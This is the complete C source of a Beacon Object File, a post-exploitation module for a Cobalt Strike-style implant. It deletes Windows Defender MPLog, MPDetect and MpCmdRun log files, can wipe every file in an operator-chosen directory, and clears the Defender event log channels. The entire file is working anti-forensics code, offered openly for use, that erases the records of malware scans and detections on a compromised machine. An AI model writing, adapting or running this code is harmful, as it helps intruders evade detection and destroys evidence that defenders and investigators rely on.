/*
 * bof-mplog-wipe [extra-dir]
 *
 * Extend bof-clearmplog: delete the Defender MPLog/MPDetect files that record
 * scan and detection activity, remove the MpCmdRun logs, and clear the
 * Defender event channels.
 *
 * Requires admin (the Support directory is protected).  This only removes
 * local artifacts; central/EDR copies are unaffected.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

static int wipe_dir(const char *dir, const char *pattern)
{
    char spec[1024];
    WIN32_FIND_DATAA fd;
    HANDLE h;
    int n = 0;

    bof_strncpy(spec, dir, sizeof(spec));
    bof_strncat(spec, "\\", sizeof(spec) - bof_strlen(spec) - 1);
    bof_strncat(spec, pattern, sizeof(spec) - bof_strlen(spec) - 1);

    h = KERNEL32$FindFirstFileA(spec, &fd);
    if (h == INVALID_HANDLE_VALUE)
        return 0;
    do {
        char path[1200];
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
            continue;
        bof_strncpy(path, dir, sizeof(path));
        bof_strncat(path, "\\", sizeof(path) - bof_strlen(path) - 1);
        bof_strncat(path, fd.cFileName, sizeof(path) - bof_strlen(path) - 1);
        KERNEL32$SetFileAttributesA(path, FILE_ATTRIBUTE_NORMAL);
        if (KERNEL32$DeleteFileA(path)) {
            BeaconPrintf(CALLBACK_OUTPUT, "[+] deleted %s\n", path);
            n++;
        } else {
            BeaconPrintf(CALLBACK_OUTPUT, "[-] %s: %lu\n", path,
                         (unsigned long)KERNEL32$GetLastError());
        }
    } while (KERNEL32$FindNextFileA(h, &fd));
    KERNEL32$FindClose(h);
    return n;
}

static void clear_log(const char *channel)
{
    wchar_t wc[512];
    if (bof_a2w(channel, wc, 512) <= 0) return;
    if (WEVTAPI$EvtClearLog(NULL, wc, NULL, 0))
        BeaconPrintf(CALLBACK_OUTPUT, "[+] cleared %s\n", channel);
    else
        BeaconPrintf(CALLBACK_OUTPUT, "[-] %s: %lu\n", channel,
                     (unsigned long)KERNEL32$GetLastError());
}

void go(char *args, int alen)
{
    datap parser;
    char *extra = "";
    int elen = 0, total = 0;
    static const char *support =
        "C:\\ProgramData\\Microsoft\\Windows Defender\\Support";

    BeaconDataParse(&parser, args, alen);
    extra = BeaconDataExtract(&parser, &elen);
    if (!extra) extra = "";

    BeaconPrintf(CALLBACK_OUTPUT, "================ MPLog wipe ================\n");

    total += wipe_dir(support, "MPLog-*.log");
    total += wipe_dir(support, "MPDetect*.log");
    total += wipe_dir(support, "MPCmdRun*.log");
    total += wipe_dir("C:\\Windows\\Temp", "MPLog*.log");
    total += wipe_dir("C:\\Windows\\Temp", "MpCmdRun*.log");
    if (extra[0])
        total += wipe_dir(extra, "*");

    BeaconPrintf(CALLBACK_OUTPUT, "\n[event channels]\n");
    clear_log("Microsoft-Windows-Windows Defender/Operational");
    clear_log("Microsoft-Windows-Windows Defender/WHC");

    BeaconPrintf(CALLBACK_OUTPUT, "\nFiles deleted: %d\n", total);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] central telemetry and EDR copies are not affected\n");
}
